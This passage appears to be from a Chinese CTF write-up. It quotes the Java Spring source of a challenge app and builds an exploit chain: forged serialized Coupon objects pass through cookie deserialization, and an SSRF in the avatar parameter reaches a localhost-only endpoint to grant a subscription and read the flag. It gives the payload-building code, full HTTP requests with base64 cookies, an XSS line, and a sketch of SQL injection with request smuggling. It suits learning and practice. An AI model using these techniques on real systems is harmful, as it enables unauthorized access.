     if (!Pattern.matches("(com\\.app\\.(.*))|(java\\.time\\.(.*))", desc.getName())) {
       throw new InvalidClassException("Unauthorized deserialization attempt", desc.getName());
     }
     return super.resolveClass(desc);
   }
 }
```

注册的路由

```java
@PostMapping("register")
public void register(
    @Valid @RequestBody User user,
    @RequestParam(value = "avatar", defaultValue = "ui-avatars.com") String avatarProvider) throws Exception {

  try {
    String avatar = userService.getAvatar(avatarProvider, user.getUsername());
    user.setAvatar(avatar);
  } catch (Exception e) {
  }
  userService.register(user);
}
```

getAvatar 可以 SSRF

```java
@Override
public String getAvatar(String provider, String username) throws Exception {
    String avatarUrl = "http://%s/api/%s";
    avatarUrl = String.format(avatarUrl, provider, username);
    try {
        URL url = new URL(avatarUrl);
        HttpURLConnection con = (HttpURLConnection) url.openConnection();
        con.setRequestMethod("GET");
        InputStream inputStream = con.getInputStream();
        byte[] bytes = inputStream.readAllBytes();
        byte[] encoded = Base64.getEncoder().encode(bytes);
        String encodedString = new String(encoded);

        if (encodedString.length() == 0)
            return avatarUrl;
        return encodedString;
    } catch (Exception e) {
        e.printStackTrace();
        throw new Exception(e.getMessage());
    }
}
```

refresh 路由也有反序列化

```java
@PostMapping("refresh")
public void refresh(HttpServletRequest request) throws Exception {
  Cookie[] cookies = request.getCookies();

  Cookie userCookie = null;
  for (Cookie cookie : cookies) {
    if (cookie.getName().equals("user")) {
      userCookie = cookie;
      break;
    }
  }
  userService.refresh(userCookie.getValue());
}
```

refresh 会把 user cookie 反序列化得到的对象 (必须是 Blueprint 或其子类) 存入 Redis

```java
@Override
public void refresh(String session) throws Exception {
    byte[] decodedBytes = Base64.getDecoder().decode(session.getBytes());
    ByteArrayInputStream bis = new ByteArrayInputStream(decodedBytes);
    ObjectInputStream ois = new Security(bis);
    Object o = ois.readObject();
    com.app.caching.Blueprint obj = (com.app.caching.Blueprint) o;

    Cached cached = new Cached(
            obj.getId().toString(),
            o);

    cachedService.save(cached);
}
```

大致就是这几个点, 然后再整个贴一下 User 和 Coupon 相关的 Controller 和 Service

UserController

```java
package com.app.controllers;

import org.springframework.web.bind.annotation.CrossOrigin;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.PostMapping;
import org.springframework.web.bind.annotation.RequestBody;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestMethod;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.RestController;

import java.time.Duration;

import org.springframework.http.HttpHeaders;
import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseCookie;
import org.springframework.http.ResponseEntity;

import com.app.entities.User;
import com.app.services.UserService;
import com.app.utils.ExceptionHandlers;
import com.app.utils.Flag;

import jakarta.servlet.http.Cookie;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
import jakarta.validation.Valid;

@RestController
@CrossOrigin(originPatterns = "*", allowCredentials = "true", allowedHeaders = "*", methods = {
		RequestMethod.GET, RequestMethod.POST, RequestMethod.PUT, RequestMethod.DELETE, RequestMethod.OPTIONS })
@RequestMapping("/api/user")
public class UserController extends ExceptionHandlers {
	private UserService userService;

	public UserController(UserService userService) {
		super();
		this.userService = userService;
	}

	@GetMapping("")
	public ResponseEntity<User> get(
			HttpServletRequest request) throws Exception {
		String session = getSession(request);
		User user = userService.getUserBySession(session);
		if (user == null) {
			return null;
		}
		user.setPassword(null);
		return new ResponseEntity<>(user, HttpStatus.OK);
	}

	@GetMapping("/flag")
	public ResponseEntity<String> getFlag(
			HttpServletRequest request) throws Exception {
		String flag = "You need to subscribe to get the flag.";
		String session = getSession(request);
		User user = userService.getUserBySession(session);
		if (user == null) {
			return new ResponseEntity<>(flag, HttpStatus.OK);
		}
		if (user.getSubscribed()) {
			flag = new Flag().getFlag();
		}
		return new ResponseEntity<>(flag, HttpStatus.OK);
	}

	@PostMapping("/logout")
	public void logout(
			HttpServletResponse response) throws Exception {
		ResponseCookie cookie = ResponseCookie.from("user", "")
				.maxAge(Duration.ofSeconds(0))
				.path("/")
				.build();
		response.addHeader(HttpHeaders.SET_COOKIE, cookie.toString());
	}

	@PostMapping("register")
	public void register(
			@Valid @RequestBody User user,
			@RequestParam(value = "avatar", defaultValue = "ui-avatars.com") String avatarProvider) throws Exception {

		try {
			String avatar = userService.getAvatar(avatarProvider, user.getUsername());
			user.setAvatar(avatar);
		} catch (Exception e) {
		}
		userService.register(user);
	}

	@PostMapping("login")
	public ResponseEntity<User> register(
			@Valid @RequestBody User user,
			HttpServletResponse response) throws Exception {
		User newUser = userService.login(user, response);
		newUser.setPassword(null);
		return new ResponseEntity<>(newUser, HttpStatus.CREATED);
	}

	@PostMapping("refresh")
	public void refresh(HttpServletRequest request) throws Exception {
		Cookie[] cookies = request.getCookies();

		Cookie userCookie = null;
		for (Cookie cookie : cookies) {
			if (cookie.getName().equals("user")) {
				userCookie = cookie;
				break;
			}
		}
		userService.refresh(userCookie.getValue());
	}

	private String getSession(HttpServletRequest request) {
		Cookie[] cookies = request.getCookies();

		Cookie userCookie = null;
		if (cookies != null) {
			for (Cookie cookie : cookies) {
				if (cookie.getName().equals("user")) {
					userCookie = cookie;
					break;
				}
			}
		}

		if (userCookie == null)
			return null;

		return userCookie.getValue();
	}
}
```

CouponController

```java
package com.app.controllers;

import org.springframework.web.bind.annotation.CrossOrigin;
import org.springframework.web.bind.annotation.PathVariable;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.RestController;

import java.net.InetAddress;

import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseEntity;

import com.app.caching.Coupon;
import com.app.services.CouponService;
import com.app.utils.ExceptionHandlers;

import jakarta.servlet.http.HttpServletRequest;
import jakarta.validation.Valid;

@RestController
@CrossOrigin()
@RequestMapping("/api/coupon")
public class CouponController extends ExceptionHandlers {
    private CouponService couponService;

    public CouponController(CouponService couponService) {
        super();
        this.couponService = couponService;
    }

    @RequestMapping("/{id}")
    public ResponseEntity<Coupon> get(
            @PathVariable("id") String id,
            HttpServletRequest request) {
        validateOrigin(request);
        Coupon todo = couponService.getCouponById(id);
        return new ResponseEntity<>(todo, HttpStatus.OK);
    }

    @RequestMapping("/generate/{code}")
    public ResponseEntity<Coupon> create(
            @Valid @PathVariable String code,
            HttpServletRequest request) throws Exception {
        validateOrigin(request);
        Coupon newCoupon = couponService.createCoupons(code);
        return new ResponseEntity<>(newCoupon, HttpStatus.CREATED);
    }

    @RequestMapping("/use/{id}")
    public void create(
            @Valid @PathVariable String id,
            @RequestParam(value = "userId", defaultValue = "0") String userId,
            HttpServletRequest request) throws Exception {
        validateOrigin(request);
        couponService.useCoupon(id, userId);
    }

    private void validateOrigin(HttpServletRequest request) {
        try {

            InetAddress requestAddress = InetAddress.getByName(request.getRemoteAddr());
            String uri = requestAddress.toString().split("/")[1];

            boolean isLocalhost = uri.equals("127.0.0.1");

            if (isLocalhost) {
                return;
            } else {
                throw new Exception("Not allowed");
            }
        } catch (Exception e) {
            System.out.println(e);
            throw new RuntimeException(e);
        }

    }
}
```

UserServiceImpl

```java
package com.app.services;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;
import java.util.List;

import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.context.annotation.Bean;
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.security.crypto.password.PasswordEncoder;
import org.springframework.stereotype.Service;

import com.app.caching.Cached;
import com.app.entities.User;
import com.app.exceptions.ResourceNotFoundException;
import com.app.repositories.UserRepository;
import com.app.services.Security;

import jakarta.servlet.http.Cookie;
import jakarta.servlet.http.HttpServletResponse;

import java.net.HttpURLConnection;
import java.net.URL;

@Service
public class UserServiceImpl implements UserService {

    private UserRepository userRepository;

    @Autowired
    private CachedService cachedService;

    @Bean
    public PasswordEncoder encoder() {
        return new BCryptPasswordEncoder();
    }

    public UserServiceImpl(UserRepository userRepository) {
        super();
        this.userRepository = userRepository;
    }

    @Override
    public User getUserById(String id) {
        Long longId = Long.parseLong(id);
        User existingUser = userRepository
                .findById(longId)
                .orElseThrow(() -> new ResourceNotFoundException(
                        "user not found with id: " + id));
        return existingUser;
    }

    @Override
    public User getUserBySession(String session) throws Exception {
        if (session == null) {
            return null;
        }
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(session.getBytes());
            ByteArrayInputStream bis = new ByteArrayInputStream(decodedBytes);
            ObjectInputStream ois = new Security(bis);
            Object o = ois.readObject();
            com.app.caching.User obj = (com.app.caching.User) o;
            return getUserById(obj.getId());
        } catch (Exception e) {
            return null;
        }
    }

    @Override
    public String getAvatar(String provider, String username) throws Exception {
        String avatarUrl = "http://%s/api/%s";
        avatarUrl = String.format(avatarUrl, provider, username);
        try {
            URL url = new URL(avatarUrl);
            HttpURLConnection con = (HttpURLConnection) url.openConnection();
            con.setRequestMethod("GET");
            InputStream inputStream = con.getInputStream();
            byte[] bytes = inputStream.readAllBytes();
            byte[] encoded = Base64.getEncoder().encode(bytes);
            String encodedString = new String(encoded);

            if (encodedString.length() == 0)
                return avatarUrl;
            return encodedString;
        } catch (Exception e) {
            e.printStackTrace();
            throw new Exception(e.getMessage());
        }
    }

    @Override
    public void register(User user) throws Exception {
        user.setPassword(encoder().encode(user.getPassword()));
        List<User> existing = userRepository.findByUsername(user.getUsername());

        if (existing.size() > 0) {
            throw new Exception("User already exists");
        }

        User created = new User();
        created.setUsername(user.getUsername());
        created.setPassword(user.getPassword());
        created.setAvatar(user.getAvatar());
        userRepository.save(created);
    }

    @Override
    public User login(User user, HttpServletResponse response) throws Exception {
        List<User> existing = userRepository.findByUsername(user.getUsername());

        if (existing.size() == 0) {
            throw new Exception("User does not exist");
        }

        User created = existing.get(0);

        if (!encoder().matches(user.getPassword(), created.getPassword())) {
            throw new Exception("Password is incorrect");
        }

        com.app.caching.User object = new com.app.caching.User(
                created.getId().toString(),
                created.getUsername(),
                created.getAvatar());

        Cached cached = new Cached(
                "user:" + created.getId().toString(),
                object);

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(object);
        oos.close();
        byte[] bytes = baos.toByteArray();
        byte[] encoded = Base64.getEncoder().encode(bytes);
        String encodedString = new String(encoded);
        Cookie cookie = new Cookie("user", encodedString);
        cookie.setPath("/");
        response.addCookie(cookie);
        cachedService.save(cached);
        return created;
    }

    @Override
    public void refresh(String session) throws Exception {
        byte[] decodedBytes = Base64.getDecoder().decode(session.getBytes());
        ByteArrayInputStream bis = new ByteArrayInputStream(decodedBytes);
        ObjectInputStream ois = new Security(bis);
        Object o = ois.readObject();
        com.app.caching.Blueprint obj = (com.app.caching.Blueprint) o;

        Cached cached = new Cached(
                obj.getId().toString(),
                o);

        cachedService.save(cached);
    }

    @Override
    public User updateUser(User user) {
        User existingUser = userRepository
                .findById(user.getId())
                .orElseThrow(() -> new ResourceNotFoundException(
                        "user not found with id: " + user.getId()));

        if (user.getUsername() != null)
            existingUser.setUsername(user.getUsername());
        if (user.getPassword() != null)
            existingUser.setPassword(encoder().encode(user.getPassword()));

        return userRepository.save(existingUser);
    }

    @Override
    public User deleteUser(Long id) {
        User existingUser = userRepository
                .findById(id)
                .orElseThrow(() -> new ResourceNotFoundException(
                        "user not found with id: " + id));
        userRepository.delete(existingUser);
        return existingUser;
    }
}
```

CouponServiceImpl

```java
package com.app.services;

import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.stereotype.Repository;

import com.app.caching.Cached;
import com.app.caching.Coupon;
import com.app.entities.User;

@Repository
public class CouponServiceImpl implements CouponService {

    @Autowired
    private CachedService cachedService;

    @Autowired
    private UserService userService;

    @Override
    public Coupon getCouponById(String id) {
        Cached cached = cachedService.one("coupon:" + id);
        if (cached == null) {
            return null;
        }
        return (Coupon) cached.getValue();
    }

    @Override
    public Coupon createCoupons(String code) throws Exception {

        Coupon existing = getCouponById(code);

        if (existing != null) {
            throw new Exception("Coupon already exists");
        }

        Coupon coupon = new Coupon(code, code);
        cachedService.save(new Cached("coupon:" + coupon.getId(), coupon));
        return coupon;
    }

    @Override
    public void useCoupon(String id, String userId) throws Exception {
        User u = userService.getUserById(userId);
        if (u == null) {
            throw new Exception("User not found");
        }

        Coupon coupon = getCouponById(id);

        if (coupon == null) {
            throw new Exception("Coupon not found");
        }

        if (!coupon.getIsValid()) {
            throw new Exception("Coupon is not valid");
        }

        u.setSubscribed(true);

        userService.updateUser(u);
    }
}
```

CacheServiceImpl

```java
package com.app.services;

import java.util.ArrayList;
import java.util.List;

import org.springframework.data.redis.core.HashOperations;
import org.springframework.stereotype.Repository;

import com.app.caching.Cached;

import jakarta.annotation.Resource;

@Repository
public class CachedServiceImpl implements CachedService {

    private final String hashReference = "Cached";

    @Resource(name = "redisTemplate")
    private HashOperations<String, String, Cached> hashOperations;

    @Override
    public void save(Cached cached) {
        hashOperations.put(cached.getId(), hashReference, cached);
    }

    @Override
    public Cached one(String id) {
        return hashOperations.get(id, hashReference);
    }
}
```

另外题目中存在一些 Bean, 关系如下

![image-20231124134028472](./images/01.webp)

其实也没啥好说的, 理清楚各个功能之间的关系就行

首先注册一个用户, 拿到该用户的 ID, 然后以这个 ID 构造一个 Coupon, 通过 refresh 路由反序列化 Cookie, 将 Coupon 存入 Redis

然后通过 SSRF 使用该 Coupon, 将该用户的 subscribe 属性设置为 true, 最后访问 flag 路由即可拿到 flag

构造 Coupon

```java
package com.app;

import com.app.caching.Coupon;
import com.app.caching.User;

import java.util.Base64;

public class Demo {
    public static void main(String[] args) throws Exception {
        Coupon coupon = new Coupon("coupon:2", "2");
        coupon.setValid(true);

        byte[] data1 = Serialization.serialize(coupon);
        System.out.println(Base64.getEncoder().encodeToString(data1));

        User user = new User("1", "test", "123");
        byte[] data2 = Serialization.serialize(user);
        System.out.println(Base64.getEncoder().encodeToString(data2));
    }
}
```

注册

```http
POST /api/user/register HTTP/1.1
Host: 127.0.0.1:9000
Content-Length: 37
Accept: application/json, text/plain, */*
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36
Content-Type: application/json
Origin: http://ae5dffd99a33b973bcc4f.playat.flagyard.com
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Connection: close

{"username":"test","password":"test"}
```

refresh

```http
POST /api/user/refresh HTTP/1.1
Host: 127.0.0.1:9000
Accept: application/json, text/plain, */*
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36
Origin: http://ae5dffd99a33b973bcc4f.playat.flagyard.com
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Cookie: user=rO0ABXNyABZjb20uYXBwLmNhY2hpbmcuQ291cG9uAAAAAAAAAAECAAJaAAdpc1ZhbGlkTAAEY29kZXQAEkxqYXZhL2xhbmcvU3RyaW5nO3hyABljb20uYXBwLmNhY2hpbmcuQmx1ZXByaW50AAAAAAAAAAECAAFMAAJpZHEAfgABeHB0AAhjb3Vwb246MgF0AAEy;
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

SSRF

```http
POST /api/user/register?avatar=127.0.0.1:9000/api/coupon/use/2?userId=1%26?x= HTTP/1.1
Host: 127.0.0.1:9000
Content-Length: 37
Accept: application/json, text/plain, */*
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36
Content-Type: application/json
Origin: http://ae5dffd99a33b973bcc4f.playat.flagyard.com
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Connection: close

{"username":"test","password":"test"}
```

get flag

```http
GET /api/user/flag HTTP/1.1
Host: 127.0.0.1:9000
Accept: application/json, text/plain, */*
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36
Origin: http://ae5dffd99a33b973bcc4f.playat.flagyard.com
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8
Cookie: user=rO0ABXNyABRjb20uYXBwLmNhY2hpbmcuVXNlcgAAAAAAAAABAgACTAAGYXZhdGFydAASTGphdmEvbGFuZy9TdHJpbmc7TAAIdXNlcm5hbWVxAH4AAXhyABljb20uYXBwLmNhY2hpbmcuQmx1ZXByaW50AAAAAAAAAAECAAFMAAJpZHEAfgABeHB0AAExdAA0ZXlKcFpDSTZJakVpTENKamIyUmxJam9pTVNJc0ltbHpWbUZzYVdRaU9tWmhiSE5sZlE9PXQABHRlc3Q=;
Connection: close
```

## revenge *

题目来源于 Balsn CTF 2023 1linenginx

<https://gist.github.com/arkark/32e1a0386360fe5ce7d63e141a74d7b9>

XSS

```
http://10.4.96.121:8080/?q=,&msg=<script>alert(0)</script>
```

思路是通过 PostgreSQL 注入写文件, 然后配合 nginx 请求走私构造 XSS 拿到 proxy.local 中的 cookie (flag)

不过听说还有个更简单的解法, 虽然 cookie 的 Domain 为 `proxy.local`, 但是实际上这个 Domain 不区分端口, 所以使用 `proxy.local:8080` 就能访问到最开始的 flask 网站, 配合 XSS 直接就可以拿到 flag

有时间再复现

## messydriver *

有时间再复现
